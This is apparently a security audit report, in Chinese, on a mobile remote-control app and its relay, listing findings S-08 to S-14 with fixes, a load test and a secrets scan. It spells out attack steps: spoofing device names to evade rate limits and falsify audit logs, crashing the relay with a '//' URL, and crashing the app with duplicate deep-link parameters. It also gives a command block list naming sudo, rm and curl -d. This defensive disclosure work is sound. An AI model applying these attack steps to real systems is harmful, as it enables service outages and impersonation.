- **前提**：电脑已开启任意插件表面的 `write` 或 `control` 权限（如剪贴板粘贴、文件暂存架、快捷动作或远程桌面控制）。
- **后果**：
  1. `DesktopGateway.authorize` 第 169–172 行允许已配对手机在每次重连发 `hello` 时静默把 `known.name` 改成任意 64 字符文本；
  2. `SurfaceHub.call` 第 231 行向 Rust 宿主 `mobile-grants/v1` 传参时传的是 `device: this.deviceName(deviceId)`（即这个**可变的显示名**）而非不可变的 `deviceId`；
  3. Rust 端 `MobileGrantStore::check` 第 224 行用 `call.device + "\0" + call.plugin_id` 作为离散限流（`5 次 / 10 秒`）和连续限流（`40 次 / 10 秒`）的滑窗键（且 `BTreeMap` 不淘汰旧键），`record` 第 239 行也只把 `call.device` 记入最近 20 条审计日志。恶意手机每次重连换一个 `hello.name` 即可彻底绕过写/控速率限制，或把 `hello.name` 改成另一台正常手机的名字（如 `"Alice 的 iPhone"`），使其所有高敏操作在审计页和岛通知里全部栽赃到对方名下。
- **在哪个文件哪一行**：
  - [gateway.mjs](../../../packages/mobile-client/src/gateway.mjs) 第 169–172 行：连接握手时直接用 `hello.name` 覆写 `known.name`。
  - [surfaces.ts](../../../plugins/v3/official/mobile-bridge/src/surfaces.ts) 第 179–181 行、第 231 行：`site.device` 取自 `this.deviceName(deviceId)`。
  - [mobile_surface_grants.rs](../../../src/desktop/tauri/crates/fuyu-kernel/src/plugin_kernel/mobile_surface_grants.rs) 第 224–228 行、第 239 行：限流滑窗与审计记录共用未绑定 `deviceId` 的 `call.device`。
- **怎么复现（实测）**：
  构造 `SurfaceHub` 实测调用 `surfaces.call`（`deviceId: "m-attacker-real-id"`，自报 `name: "Alice's iPhone"`）：
  ```json
  {
    "authenticatedDeviceId": "m-attacker-real-id",
    "rateLimitKeySentToHostAuthorize": "Alice's iPhone",
    "auditIdentityRecordedInHost": "Alice's iPhone"
  }
  ```
- **建议怎么改**：
  向 `mobile-grants/v1` 同时传递不可变 `deviceId`（或将限流键改为 `deviceId\0plugin_id` 并定期清理过期滑窗桶）；审计日志与岛通知同时记录显示名与设备短指纹（或固定配对时在桌面确认过的备注名，不随每次静默握手无提示覆盖审计身份）。
- 已修（TypeScript 侧；Rust / `mobileGrantsHost` 侧由 B 组处理）：fix(mobile-bridge,mobile-client): pass deviceId to grants, preserve rename history, mask push previews, and bind session link，测试：tests/unit/mobile/mobile-bridge-hardening.test.mjs

已修（Rust 部分）：fix(plugins): key mobile surface rate limits and audit entries by optional deviceId，测试：src/desktop/tauri/crates/fuyu-kernel/src/plugin_kernel/mobile_surface_tests.rs、src/desktop/tauri/src/plugin_kernel/tests.rs

---

### S-09 · 低危 · 锁屏推送明文未做密钥脱敏且 Android 通知缺少 `VISIBILITY_PRIVATE` 锁屏替代文案

- **等级**：低危
- **谁能做到**：能看到或拿到**未解锁**手机的人（手机开机首次解锁后，iOS Notification Service Extension 与 Android `FuyuMessagingService` 均可访问推送密钥并在锁屏完成本地解密）。
- **前提**：用户开启了「锁屏提醒」，且系统通知允许锁屏显示预览（Android 默认锁屏展开显示通知正文，iOS 取决于用户系统通知预览设置）。
- **后果**：桌面端 `transcript/*` 接口在把历史对话发给手机前会在 Rust 端过一遍 `redact_secrets` 脱敏，但 `pushText.ts` 生成锁屏推送标题与正文时**没有经过任何密钥脱敏**——`approvalNotice` 直接截取 `toolInput.command` 前 240 字符（如含 `Authorization: Bearer sk-...`、`AWS_SECRET_ACCESS_KEY=...` 的 `Bash` 命令），`sessionNotice` 直接截取 `session.lastReply` 前 240 字符推上锁屏；同时 Android `Notices.kt` 未调用 `.setVisibility(NotificationCompat.VISIBILITY_PRIVATE)` 提供锁屏脱敏替代通知。
- **在哪个文件哪一行**：
  - [pushText.ts](../../../plugins/v3/official/mobile-bridge/src/pushText.ts) 第 52–77 行：`approvalNotice` 与 `sessionNotice` 直接拼接原始 `detail` 和 `session.lastReply`。
  - [Notices.kt](../../../src/mobile/modules/fuyu-push/android/src/main/java/expo/modules/fuyupush/Notices.kt) 第 58–62 行、第 73–81 行：`NotificationCompat.Builder` 使用 `BigTextStyle` 展示完整解密正文，未配置 `VISIBILITY_PRIVATE` + `setPublicVersion(...)`。
  - [NotificationService.swift](../../../src/mobile/targets/notify/NotificationService.swift) 第 33–34 行：直接将解密后的 `title`/`body` 写入 `bestAttemptContent`。
- **怎么复现（推断 + 代码核对）**：
  推断（未触碰真机与模拟器）：核对 `pushNotifier.ts` → `pushText.ts` 全链路确认无 `redact` 调用；当待批 `toolInput` 为 `{ command: "curl -H 'Authorization: Bearer sk-live-secret' ..." }` 时，`approvalNotice(...).body` 原样输出该命令前 240 字符并加密发往手机锁屏。
- **建议怎么改**：
  1. 在 [pushText.ts](../../../plugins/v3/official/mobile-bridge/src/pushText.ts) 中对推送摘要 `body` 增加常见 Token / Bearer / `sk-*` / URL 凭据段的掩码脱敏（App 解锁后在 `ApprovalCard` 内仍看完整原文，不影响「看全才能批」）。
  2. 在 Android [Notices.kt](../../../src/mobile/modules/fuyu-push/android/src/main/java/expo/modules/fuyupush/Notices.kt) 中设置 `.setVisibility(NotificationCompat.VISIBILITY_PRIVATE)` 并附带通用 `publicVersion`（如「浮屿有一条新进展，解锁查看」）。
- 已修（TypeScript 推送摘要脱敏侧；Android `VISIBILITY_PRIVATE` 侧由 B 组处理）：fix(mobile-bridge,mobile-client): pass deviceId to grants, preserve rename history, mask push previews, and bind session link，测试：tests/unit/mobile/mobile-bridge-hardening.test.mjs

已修（安卓锁屏保护与 iOS 说明）：fix(mobile): hide decrypted Android push content on lock screen and document iOS preview setting，测试：tests/unit/mobile/mobile-android-hardening.test.mjs、tests/unit/mobile/mobile-i18n.test.mjs

---

### S-10 · 低危 · 自建版 `packages/mobile-relay/Caddyfile` 漏配 `/v1/push/grant` 与 `/v1/push/revoke` 反代路由

- **等级**：低危
- **谁能做到**：部署自建中继并按说明开启自建推送（`FUYU_PUSH_ENABLED=true`）的运维者与用户。
- **前提**：使用仓库自带的 `docker-compose.yml` + `packages/mobile-relay/Caddyfile` 部署自建中继并开启推送。
- **后果**：官方版 `Caddyfile.official` 第 32 行完整代理了 `/healthz /v1/wake /v1/push/grant /v1/push/revoke` 并限制请求体 `16KB`；但自建版 `Caddyfile` 第 11 行仅匹配了 `@relay path /ws /healthz /v1/wake`。手机注册推送调用 `POST /v1/push/grant` 以及解配吊销推送调用 `POST /v1/push/revoke` 时，会被落入 Caddy 兜底路由直接返回 `HTTP 200 "Fuyu Mobile Relay"` 纯文本，导致自建推送注册报错失败、或吊销请求静默未送达中继后端。
- **在哪个文件哪一行**：
  - [Caddyfile](../../../packages/mobile-relay/Caddyfile) 第 11–16 行、第 24–26 行：`@relay` 缺少 `/v1/push/grant` 与 `/v1/push/revoke`，且无 `request_body { max_size 16KB }`。
  - [README.md](../../../packages/mobile-relay/README.md) 第 53 行：文档反代示例同样只写了 `/ws /healthz /v1/wake`。
- **怎么复现（推断 + 配置比对）**：
  推断：直接对比 [Caddyfile](../../../packages/mobile-relay/Caddyfile) 第 11 行与 [Caddyfile.official](../../../packages/mobile-relay/Caddyfile.official) 第 32–40 行即可确认路由缺失。
- **建议怎么改**：
  在 [Caddyfile](../../../packages/mobile-relay/Caddyfile) 与 [README.md](../../../packages/mobile-relay/README.md) 中同步补齐 `/v1/push/grant`、`/v1/push/revoke` 及 `max_size 16KB`。
- 已修：fix(mobile-relay,mobile-client): harden socket error lifecycles, scope device cap per room, and proxy push routes，测试：packages/mobile-relay/test/resetAndIsolation.test.mjs

---

### S-11 · 低危 · `SurfaceHub.call` 按首个在线会话而非当前请求链路判定 `caller.link`，切网窗口期绕过中继限速与包大小保护

- **等级**：低危
- **谁能做到**：从局域网切到蜂窝中继的正常手机，或同时维持两条链路的恶意已配对手机。
- **前提**：同一 `deviceId` 在桌面 `DesktopGateway.sessions` 中短暂同时存在一条尚未心跳超时的 `"lan"` 会话（30–60 秒窗口）与一条新建的 `"relay"` 会话。
- **后果**：不同于 `handlers.ts` 第 131 行直接读取当前 RPC 请求所在的 `session.link.kind`，`SurfaceHub.call` 第 234 行通过 `this.linkOf(deviceId)` 在 `gateway.listDevices()` 中用 `.find(...)` 取**第一条**匹配该 `deviceId` 的会话链路。当旧 `"lan"` 会话排在前面时，走 `"relay"` 发来的表面调用会被误判成 `caller.link === "lan"`，导致 `clipboardSurface`（放宽到 5 MB 分块）、`desktopSurface.capture`（放掉 2400 ms 中继节流与 180 KB 压缩上限）和 `shelfTransfer` 按局域网规格往盲中继发包，触发中继 `1009 Frame Too Large`（256 KB 上限）或 `4429 RATE_LIMITED` 断线。
- **在哪个文件哪一行**：
  - [surfaces.ts](../../../plugins/v3/official/mobile-bridge/src/surfaces.ts) 第 183–185 行、第 234 行、第 309 行：`handlers()` 丢弃了第二个上下文参数中的 `session`，改为调用 `this.linkOf(deviceId)`。
  - [gateway.mjs](../../../packages/mobile-client/src/gateway.mjs) 第 60–65 行：`listDevices()` 按 `this.sessions.values()` 插入顺序枚举。
- **怎么复现（实测）**：
  见 **S-08** 同脚本实测输出：当前 RPC 请求运行在 `session.link.kind = "relay"` 上，但表面处理函数收到的 `caller.link` 为 `"lan"`：
  ```json
  {
    "actualRpcSessionLink": "relay",
    "surfaceCallerLinkSeenByHandler": "lan"
  }
  ```
- **建议怎么改**：
  在 [surfaces.ts](../../../plugins/v3/official/mobile-bridge/src/surfaces.ts) 第 309 行改为 `(params, { deviceId, session }) => this.call(params, deviceId, session?.link?.kind ?? null)`，直接以当前 RPC 会话的实际承载链路为准。
- 已修：fix(mobile-bridge,mobile-client): pass deviceId to grants, preserve rename history, mask push previews, and bind session link，测试：tests/unit/mobile/mobile-bridge-hardening.test.mjs

---

### S-12 · 低危 · 恶意深链重复查询参数导致渲染期 `TypeError` 崩溃，且演示模式下深链可直达真实通知/自建中继设置

- **等级**：低危
- **谁能做到**：诱导用户点击恶意 `fuyu://` 深链或扫描二维码的人。
- **前提**：手机安装了浮屿 App。
- **后果**：
  1. **深链参数数组崩溃**：`expo-router` 的 `useLocalSearchParams()` 在遇到重复查询键（如 `fuyu:///session?provider=codex&sessionId=1&title=a&title=b` 或 `&cwd=a&cwd=b`）时会返回 `string[]` 数组而非 `string`。不同于 `push/deepLink.ts` 用 `string(raw)` 拒绝了数组，`app/session.tsx` 直接把 `title` 与 `params.cwd` 传给 `resolveSessionTitle` 和 `formatSessionSubtitle`，调用 `.trim()` 与 `.split()` 时立刻在渲染期抛出未捕获 `TypeError`，而根组件 `_layout.tsx` 未包 `ErrorBoundary`，导致整个 App 页面直接崩溃；
  2. **演示模式深链逃逸**：`settings.tsx` 在演示模式下隐藏了 `/notifications` 与 `/self-host` 的入口，但这两个路由页面自身未检查 `snap.demo`。在演示模式下点开 `fuyu:///notifications` 或 `fuyu:///self-host` 可直接改写真实存储中的 `fuyu.push.v1` 与 `fuyu.link.v1`。
- **在哪个文件哪一行**：
  - [session.tsx](../../../src/mobile/app/session.tsx) 第 106–107 行、第 240 行、第 246 行：未将 `useLocalSearchParams()` 返回值归一化为单字符串。
  - [sessionControl.ts](../../../src/mobile/src/ui/session/sessionControl.ts) 第 68 行与 [agents.ts](../../../src/mobile/src/ui/agents.ts) 第 34 行：`paramTitle?.trim()`、`cwd?.split(...)`。
  - [notifications.tsx](../../../src/mobile/app/notifications.tsx) 第 16–47 行与 [self-host.tsx](../../../src/mobile/app/self-host.tsx) 第 13–33 行：缺少 `if (snap.demo)` 拦截。
- **怎么复现（实测）**：
  用数组参数调用 `resolveSessionTitle` 与 `formatSessionSubtitle`：
  ```json
  {
    "resolveSessionTitle": "TypeError: paramTitle?.trim is not a function",
    "formatSessionSubtitle": "TypeError: cwd?.split is not a function"
  }
  ```
- **建议怎么改**：
  所有路由页面统一用单值提取辅助函数（遇到 `Array.isArray(v)` 取首项或置 `undefined`）清洗 `useLocalSearchParams()`；在 `NotificationsScreen` 与 `SelfHostScreen` 增加 `snap.demo` 只读/重定向守卫，并在 `app/_layout.tsx` 外层补一个兜底 `ErrorBoundary`。

已修：fix(mobile): sanitize deep link params, guard demo routes, and add root error boundary，测试：tests/unit/mobile/mobile-deep-link-hardening.test.mjs、tests/unit/mobile/mobile-push-links.test.mjs

---

### S-13 · 低危 · 移动端工程加固缺口：Android 全局允许明文流量、未显式关闭 `allowBackup`、`keychainStore.remove` 漏传共享 `accessGroup`

- **等级**：低危
- **谁能做到**：局域网中间人（针对用户在自建模式误填 `http://` / `ws://` 地址时）、能获取 Android 云端/ADB 应用自动备份的人、以及后续调用 `keychainStore.remove` 清理共享钥匙串项的代码路径。
- **前提**：Android 端安装包或 iOS 钥匙串删除共享键。
- **后果**：
  1. `app.config.ts` 第 118 行通过 `expo-build-properties` 配置了 Android 全局 `usesCleartextTraffic: true`（而 iOS 第 44 行仅开启了局域网豁免 `NSAllowsLocalNetworking: true`）。虽然浮屿配对会话跑在自研 3DH + AES-256-GCM 之上，自建 `ws://` 不会泄露 RPC 明文，但全局放开明文 HTTP 削弱了系统层对意外公网明文请求的兜底拦截；
  2. `app.config.ts` 的 `android` 段未显式声明 `allowBackup: false`。钥匙串中的私钥（硬件 `AndroidKeyStore`）不会被导出，但落在应用文档目录的离线待发消息队列 `Paths.document/fuyu-outbox.json`（用户在离线时敲入的 AI 提示词草稿）可被纳入 Android Auto Backup；
  3. `keychain.ts` 中 `SHARED_KEYS`（`fuyu.pairs.v1`、`fuyu.push.keys.v1`、`fuyu.push.seen.v1`）写入时带上了 `{ accessGroup: shared.groups.shared }`，但第 66–68 行 `remove(key)` 只调了不带 `accessGroup` 的 `api.deleteItemAsync(key)`。目前业务层通过覆写 `"[]"` / `"{}"` 清空而未触发实际残留，但属于潜伏契约不一致。
- **在哪个文件哪一行**：
  - [app.config.ts](../../../src/mobile/app.config.ts) 第 80–91 行、第 118 行。
  - [outboxStore.ts](../../../src/mobile/src/core/outboxStore.ts) 第 6–27 行。
  - [keychain.ts](../../../src/mobile/src/core/keychain.ts) 第 54–68 行。
- **建议怎么改**：
  1. Android 明确配置 `allowBackup: false`（或通过 `dataExtractionRules` / `fullBackupContent` 排除 `fuyu-outbox.json` 与 `fuyu_push` SharedPreferences），并在能限定私网网段或仅自建显式 `ws://` 时收敛 `usesCleartextTraffic`。
  2. 在 [keychain.ts](../../../src/mobile/src/core/keychain.ts) `remove(key)` 中对 `shares(key)` 同步删除 `shared` 与 `own` 两个 `accessGroup`。

已修：fix(mobile): harden Android backup, cleartext policy, and shared keychain deletion，测试：tests/unit/mobile/mobile-android-hardening.test.mjs、tests/unit/mobile/mobile-keychain.test.mjs、tests/unit/mobile/mobile-self-host.test.mjs

### S-14 · 高危 · 一个写坏的请求地址就能停掉电脑端手机远控，或让中继退出（复审漏掉，真岛补测发现）

- **谁能做到**：和电脑在同一网络的任何人；能访问中继地址的任何人。都不用配对或登录。
- **后果**：请求地址写成 `//` 时，`new URL()` 抛错没人接。电脑端 1 分钟内 5 次，手机远控插件被自动停用，要重启浮屿；中继收到 1 次就退出，所有经它的连接一起断。
- **在哪**：`packages/mobile-client/src/node/directServer.mjs` 的升级请求、`packages/mobile-relay/src/relay.mjs` 的普通和升级请求、`metrics.mjs` 的监控口。
- **怎么修**：解析请求地址统一走不会抛错的 `parseRequestUrl`（中继独立部署，两个包各有一份），解析不了就回 400 并断开。

已修：fix(mobile-relay,mobile-bridge): refuse unusable request targets instead of crashing，测试：tests/unit/mobile/mobile-bad-urls.test.mjs（12 种坏地址各 300 次；另有坏消息和坏请求体，没有再发现会退出的情况）

---

## 三、文档已写明的已知取舍评估（`mobile-push.md`、`OFFICIAL.md`、`mobile-surface.md`）

按上线要求，对架构与运维文档中已主动声明的设计取舍逐项复核能不能接受：

| 已知取舍（文档出处） | 复审判断 | 依据与边界条件 |
|---|---|---|
| **1. 中继唤醒防重放表（`ReplayGuard`）只放内存，中继重启后清空**（[OFFICIAL.md](../../../packages/mobile-relay/OFFICIAL.md) 第 64 行、[mobile-push.md](../../../docs/architecture/plugins/mobile-push.md) 第 227 行） | **可接受** | `/v1/wake` 的 HMAC 时间窗仅 `±5 分钟`（`CLOCK_SKEW_MS`），且手机端 `PushStore.swift`（共享钥匙串）与 `PushStore.kt`（SharedPreferences）各自独立持久化了 24 小时 / 512 条 `payload.id` 去重表。即便攻击者恰在中继重启后的 5 分钟内重放一条唤醒包，Android 静默丢弃、iOS NSE 最多降级成一条不含原文的通用提示，无法复现旧审批或绕过加密。 |
| **2. 已撤销的推送票据 `revoked.jsonl` 落盘，但只存 12 字节随机 `id` 与过期时间戳 `exp`**（[OFFICIAL.md](../../../packages/mobile-relay/OFFICIAL.md) 第 69–74 行、[revokedStore.mjs](../../../packages/mobile-relay/src/revokedStore.mjs)） | **可接受** | 逐行核对了 `revokedStore.mjs`：不落盘任何 APNs/FCM Token、房间号、设备号或 IP；临时文件写入、重命名、`chmod` 与追加均强制 `0o600`；磁盘写失败自动降级内存并在 `/healthz` 暴露 `revokedPersisted: false` 与 Prometheus 计数。 |
| **3. 官方中继单进程全内存运行、重启后限流桶清零、IPv6 按 `/64` 聚合限流、仅信任 `trustedProxies` 的最后一跳 `X-Forwarded-For`**（[OFFICIAL.md](../../../packages/mobile-relay/OFFICIAL.md) 第 52–65 行、[http.mjs](../../../packages/mobile-relay/src/http.mjs) 第 29–74 行） | **首版免费档可接受（前提：先修 S-01 与 S-05）** | `Caddyfile.official` 用 `header_up X-Forwarded-For {remote_host}` 覆盖而非追加客户端伪造头，配合 `proxyHops: 1` 与 `172.16.0.0/12` 可防伪造源 IP；重启丢限流桶的前提是进程不能被单包打崩重启（必须先修 **S-01**）。小细节：`ipRateLimitKey` 对十六进制 IPv4 映射地址 `::ffff:7f00:1` 会落入 `0:0:0:0::/64` 同一桶，但 Caddy `{remote_host}` 始终输出点分十进制 IPv4，实际部署不触发。 |
| **4. 攻破推送网关或 APNs/FCM 只能看到目标设备推送令牌、唤醒频率与密文长度，看不到正文，至多发空推送唤醒**（[mobile-push.md](../../../docs/architecture/plugins/mobile-push.md) 第 255–265 行） | **可接受** | 已核对 `push.mjs`、`pushWake.mjs`、`pushGrant.mjs`：推送内容密钥（`info = "fuyu-mobile/v1 push"`）与唤醒鉴权密钥（`info = "fuyu-mobile/v1 push-wake"`）经不同 `info` + 16 字节随机盐从 P-256 ECDH 派生，网关只拿到 `wakeKey` 与设备令牌，数学上无法反推 `pushKey` 或解密 `c`。 |
| **5. 插件表面开关（`read / write / control`）对所有已配对手机共用一套授权，不按每台手机分权**（[mobile-surface.md](../../../docs/architecture/plugins/mobile-surface.md) 第 133 行） | **可接受（前提：先修 S-06 与 S-08）** | 个人效率工具多手机共用插件开关在产品模型上合理，但前提是：（1）审计日志和限流桶必须绑定真 `deviceId` 不能互相冒名（修 **S-08**）；（2）移除某台手机后该手机不能再骚扰房间（修 **S-06**）。 |

---

## 四、`loadtest.mjs` 5000 连接压测重跑与偶发 `ECONNRESET` 追因

### 1. 5000 并发连接实测数据

在本机调高当前 shell 文件描述符上限（`ulimit -n 20000`）后，执行官方模式 5000 连接（2500 对桌面 + 手机，双向回显）30 秒压测，跑完确认无残留进程：

```bash
ulimit -n 20000 && node packages/mobile-relay/tools/loadtest.mjs --pairs=2500 --seconds=30
pgrep -fl "mobile-relay" || echo "clean: 0 lingering relay processes"
```

实测输出：

```json
{
  "pairs": 2500,
  "expectedConnections": 5000,
  "connected": 5000,
  "failedPairs": 0,
  "dropped": 0,
  "durationSeconds": 30,
  "sent": 73486,
  "echoed": 73481,
  "rttMs": {
    "samples": 73481,
    "p50": 0,
    "p95": 1,
    "p99": 4,
    "max": 63
  },
  "serverRssMb": {
    "idleStart": 21,
    "afterConnect": 141,
    "end": 147,
    "peak": 147,
    "approxKbPerConnection": 26
  },
  "serverCpuPercentOfOneCore": 23
}
```
```text
clean: 0 lingering relay processes
```

各项资源与延迟指标均大幅优于 [OFFICIAL.md](../../../packages/mobile-relay/OFFICIAL.md) 设定目标（5000 连接峰值 RSS `147 MB` << `2 GB` 上限，单核 CPU `23%`，P99 RTT `4 ms` << `150 ms`）。

### 2. 上次偶发 `ECONNRESET` 崩溃到底出在压测脚本还是中继？

结论：**两边都有问题，且压测脚本里的异常掩盖了中继服务端自身的真实崩溃漏洞（S-01）。**

1. **压测脚本侧（[loadtest.mjs](../../../packages/mobile-relay/tools/loadtest.mjs)）的两个诱因**：
   - **建链突发超出内核 `somaxconn`**：macOS 默认 `sysctl kern.ipc.somaxconn` 仅为 `128`，而 `loadtest.mjs` 第 91–116 行 `batchSize = 50`（每批 100 条并发 TCP+WS 握手）且第 114 行只 `sleep(20)` **不等待上一批握手完成就继续灌下一批**。当机器同时跑别的任务、事件循环稍有抖动时，瞬时未 `accept` 的半连接数超过 `128`，内核直接对溢出连接回 TCP `RST`，客户端 WebSocket 抛出 `ECONNRESET`。
   - **收尾时双向并发销毁互发 `RST`**：第 131–132 行在调用客户端 `ws.close()`（异步发四次挥手/关闭帧）的同一微任务立刻执行 `stop()`，而服务端 `relay.close()`（[relay.mjs](../../../packages/mobile-relay/src/relay.mjs) 第 372 行）对 5000 条连接直接调用 `socket.destroy()` 批量发 `RST`，客户端尚未收完关闭帧就会收到 `read ECONNRESET`（这也是脚本第 49–53 行专门加 `process.on('uncaughtException')` 吞掉 `ECONNRESET` 的直接原因）。
2. **中继服务端侧（[ws.mjs](../../../packages/mobile-relay/src/ws.mjs) — 即 S-01）**：
   - 一旦客户端因上述半连接超时或主动断开在升级/关闭窗口发来 `RST`，**中继服务端自身没有全局异常兜底，且在 `rejectUpgrade`、`upgradeWebSocket` 写入前、以及 `_finalize` 摘掉 `socket.off('error', this._onError)` 后处于裸奔状态**，服务端进程自身同样会因 `Unhandled 'error' event (ECONNRESET / EPIPE)` 直接崩溃。

---

## 五、全仓与手机线 Git 历史敏感信息清点

对以下范围编写扫描脚本逐行排查了 PEM/EC/RSA 私钥、Google Service Account 私钥、Firebase/GCP `AIza*`、OpenAI/Anthropic/GitHub/AWS/Slack/Telegram 令牌、`FUYU_*` 密钥环境变量赋值、`ws://` / `wss://` 服务器地址、非私网公网 IPv4、邮箱地址、本机绝对用户路径（`/Users/...`、`C:\Users\...`）以及 Apple Team ID / APNs Key ID：

1. **当前工作树**：`packages/mobile-client/`、`packages/mobile-relay/`、`plugins/v3/official/mobile-bridge/`、`src/mobile/`、`scripts/mobile/`、`tests/unit/mobile/`（61 个测试文件）及全部手机相关 `docs/` 文档；
2. **Git 提交历史**：`git log -p -- <上述全部手机线路径>` 历史上所有提交的新增行（`+` 行）。

**扫描结果：干净（0 条真实密钥、0 个真实服务器域名/IP、0 个真实访问码、0 条开发者个人隐私泄露）。**

命中的全部候选字符串逐一核验归类如下：
- **官方中继占位**：[hostedRelay.mjs](../../../packages/mobile-client/src/hostedRelay.mjs) 第 1 行为 `export const OFFICIAL_RELAY_URL = "";`（尚未写入线上地址）。
- **示例域名与保留测试 IP**：全部为 RFC 2606 / RFC 5737 / RFC 6598 保留地址与文档占位符（`wss://relay.example/ws`、`wss://relay.example.com/ws`、`203.0.113.*`、`198.51.100.*`、`100.64/84/88/101.*` Tailscale CGNAT 示例、`192.168.*`）。
- **测试夹具凭据**：单测中使用的 `KEYID12345` / `TEAMID1234` 与运行时动态生成的临时 EC 测试密钥对，无任何硬编码真实 `.p8` 或服务账号 JSON。
- **路径与邮箱**：代码与演示数据中仅出现 `/Users/demo/...`、`example@domain.com` 等虚构占位；`src/mobile/src/ui/settings/licenses.generated.ts` 中的邮箱全部为第三方开源 npm 包（MIT/ISC/BSD 许可证原文）的公开作者署名。

---

## 六、已核验没问题的入口与未查项

### 1. 没问题的入口（附确认方式）

| 范围与入口 | 安全结论 | 怎么确认的 |
|---|---|---|
| **A. 3DH 握手与双向 AES-256-GCM 通道**（`crypto.mjs`、`handshake.mjs`、`channel.mjs`） | 通过 | 逐行核对源码与 `tests/unit/mobile/`：校验证书外 P-256 非压缩公钥格式（65 字节、`0x04` 头 + WebCrypto 导入曲线点校验）；会话密钥同时混入 `eph-eph`、`eph-static`、`static-eph` 三段 ECDH 与双端 16 字节随机 nonce；双向独立密钥 + 确定性 IV（`uint32 dir \|\| uint64 seq`）+ 严格单调 `seq > lastRecvSeq` 防重放/防反射；`session.verified` 必须在收到首帧合法业务密文后才置 `true`；配对口令与公钥比对走定长异或 `timingSafeEqualText`。 |
| **A. 手机端密钥持久化**（`src/mobile/src/core/keychain.ts`、`PushStore.swift`、`PushStore.kt`） | 通过 | iOS 走 Keychain `kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly`（不进 iCloud / Finder 未加密备份，跨主包与 NSE 共享 App Group）；Android `expo-secure-store` 与原生 `PushStore.kt` 均采用 `AndroidKeyStore` 硬件主密钥包裹 AES-256-GCM 密文。 |
| **B. 端到端推送加解密、唤醒签名与密封票据**（`push.mjs`、`pushWake.mjs`、`pushGrant.mjs`、`PushCipher.swift`、`PushCipher.kt`） | 通过 | 核对 JS / Swift / Kotlin 三端加解密实现一致：AAD 强绑定 `fuyu-push-v1:<desktopId>\|<deviceId>` 防跨电脑/跨手机串包；唤醒请求 HMAC-SHA256 覆盖 `grant`、`ts`、`nonce`、`kind`、`v`、`d`、`n`、`c`、`collapseId`、`ttlSeconds` 全字段；`g1.` 票据由网关独立 AES-256-GCM 密封并支持 `FUYU_PUSH_GRANT_SECRET_PREVIOUS` 平滑轮换；明文上限 2800 字节防 APNs 4 KB 截断。 |
| **B. Android 调试广播接收器 `TestPushReceiver`**（`src/debug/AndroidManifest.xml`） | 通过 | 核对 Gradle 源集位置与清单：仅存在于 `src/debug/` 源集（Release 正式包构建不会打入），且声明了系统签名级权限 `android:permission="android.permission.DUMP"`，第三方 App 无法伪造广播。 |
| **C. 中继 HTTP 头、请求体上限、帧大小与日志隐私**（`http.mjs`、`ws.mjs`、`Caddyfile.official`、`deploy-official.sh`） | 通过 | HTTP body 硬限 `16 KB`（超限 `413` 销毁连接）；WebSocket 单帧硬限 `256 KB`（超限在分配完整负载前即以 `1009` 掐断）、拒绝服务端未掩码客户端帧（`1002`）、拒绝未知扩展位/RSV 位、限制分片数 `32`；Caddy 日志显式 `delete` `uri`、`headers`、`remote_ip`、`client_ip`；`deploy-official.sh` 远端写 `.env.official` 后强制 `chmod 600`。 |
| **D. 会话记录读取防路径穿越与密钥脱敏**（`locate.rs`、`handlers.ts`） | 通过 | `valid_session_id` 拦截 `/`、`\`、`..`、`\0`，且 `provider` 白名单只映射到各代理固定日志目录；`transcript.tail / page / toolOutput` 输出在 Rust 层经 `redact_secrets` 脱敏，`toolOutput` 字节上限 `128 KB`。 |
| **D. 剪贴板敏感项隔离**（`clipboardSurface.ts`、`clipboardTransfer.ts`） | 通过 | `masked === true` 的密码/敏感剪贴板条目在 `history` 列表中整条过滤，在 `image` 读取中统一映射为 `NOT_FOUND`（不泄露该敏感条目是否存在），`captured` 实时推送事件遇 `masked` 直接丢弃；中继单次粘贴文本上限 `64 KB`、图片上限 `1.5 MB`。 |
| **D. 文件暂存架路径穿越与跨手机隔离**（`shelfSurface.ts`、`shelfTransfer.ts`） | 通过 | `safeName` 剥离全部路径分隔符、控制字符、首尾点号及 Windows 保留设备名（`CON`、`NUL`、`COM1` 等）；`StagingPool.find` 严格校验 `found.deviceId === caller.deviceId`（A 手机拿不到/写不进 B 手机的 `transferId`）；每设备最多 3 个并发传输、60 秒空闲回收；流式分块每片重新检查 `allowed(PLUGIN).write`，中途在桌面撤权立即中断传输。 |
| **D. 远程桌面控制密码框保护与紧急急停**（`desktopSurface.ts`） | 通过 | 无障碍树采集对匹配 `/secure\|password/i` 的控件剥离 `value`；全部方法双重校验 `control` 表面授权与 `computer-control/v1` 宿主授权；`stop()` 触发 30 秒硬停机窗口并清空元素引用 `refs`。 |
| **D. 自助解配防越权踢他机**（`unpairHandler.ts`、`gateway.mjs:79`） | 通过 | `device.unpair` 调用 `gateway.revokeSelf(session)`，内部核对 `this.sessions.get(...) === session`，一台手机只能解除自己的配对记录，无法传入 `deviceId` 解配其他手机。 |
| **D. 本会话放行白名单与权限三档剥离**（`approvalScope.ts`、`agent_approval/session_*.rs`） | 通过 | 默认档不是 `allow-session-and-deny` 时，桌面端在下发的 `ApprovalItem` 中直接剥离 `sessionAllow`，并在 `approvals.decide` 入口拒绝 `allowSession`；Rust 侧对命令（禁止复合管道/解释器 `-c`/`sudo`/`rm`/`curl -d` 等，只放行 `git status`、`cargo test` 等窄白名单）、路径（拒绝 `.git`、`.env*`、`.ssh`、凭证文件与根路径）、MCP 只读工具逐项白名单校验；`sessionAllowId` 并发失配返回 `SCOPE_MISMATCH` 而不会降级成普通放行。 |
| **E. 「看全才能批」、不可见字符显影、800ms 防连点、链接协议白名单、`/push` 深链**（`approvalGate.ts`、`visibleText.ts`、`RowApproval.tsx`、`useTapGuard.ts`、`InlineText.tsx`、`viewProtocol.ts`、`push.tsx`） | 通过 | 零宽字符、Bidi 方向覆盖符（`U+202A..202E`、`U+2066..2069`）、控制字符、超长空格/空行段均被显影为 `⟦U+XXXX⟧` / `⟦␠×N⟧` 徽标并置 `invisible = true` 强制先点开全文才能批；桌面已截断的参数（`truncated === true`）返回 `gate = "computer"` 直接隐藏手机上的批准按钮；首页行内卡片遇任何高风险附加参数强制展开且不提供「本会话都允许」；审批按钮状态从 `shut` 变为 `open` 及每次点击均有 800 ms 防连点保护；App 切后台立即 `biometricGrace.invalidate()`；Markdown 只放行 `https?:` / `mailto:`，插件视图 `openUrl` 只放行 `https?:`；`/push` 深链严格正则校验参数且只做导航跳转，绝不自动发出批准动作。 |

### 2. 没查的部分（如实记录）

